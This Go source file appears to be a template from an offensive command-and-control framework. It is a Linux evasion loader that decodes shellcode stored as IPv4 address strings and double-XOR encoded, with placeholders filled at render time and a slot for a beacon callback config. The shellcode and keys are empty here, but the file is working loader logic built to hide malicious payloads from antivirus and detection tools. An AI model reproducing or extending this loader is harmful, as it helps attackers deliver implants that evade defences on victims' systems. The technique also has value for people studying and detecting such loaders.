//go:build linux

package main

import (
	"fmt"
)

// _ipv4Data holds DoubleXOR-encoded PIC as IPv4 address strings (replaced at render time).
var _ipv4Data = []string{}

// _xorKey1 / _xorKey2 are random 32-byte XOR keys (replaced at render time).
var _xorKey1 = []byte{}
var _xorKey2 = []byte{}

// _padTail is the number of 0x90 padding bytes appended to the shellcode (replaced at render time).
var _padTail = 0

// _trailerJSON carries the beacon callback config (replaced at render time).
var _trailerJSON = []byte("__TRAILER_JSON__")

// decodeShellcode reverses the IPv4 → bytes → DoubleXOR encoding applied by renderEvasionLoader.
func decodeShellcode() []byte {
	var raw []byte
	for _, ip := range _ipv4Data {
		var a, b, c, d int
		if _, err := fmt.Sscanf(ip, "%d.%d.%d.%d", &a, &b, &c, &d); err != nil {
			continue
		}
		raw = append(raw, byte(a), byte(b), byte(c), byte(d))
	}
	if len(raw) == 0 {
		return nil
	}
	decoded := make([]byte, len(raw))
	for i := range raw {
		decoded[i] = raw[i] ^ _xorKey1[i%32] ^ _xorKey2[i%32]
	}
	if _padTail > 0 && _padTail < len(decoded) {
		decoded = decoded[:len(decoded)-_padTail]
	}
	return decoded
}

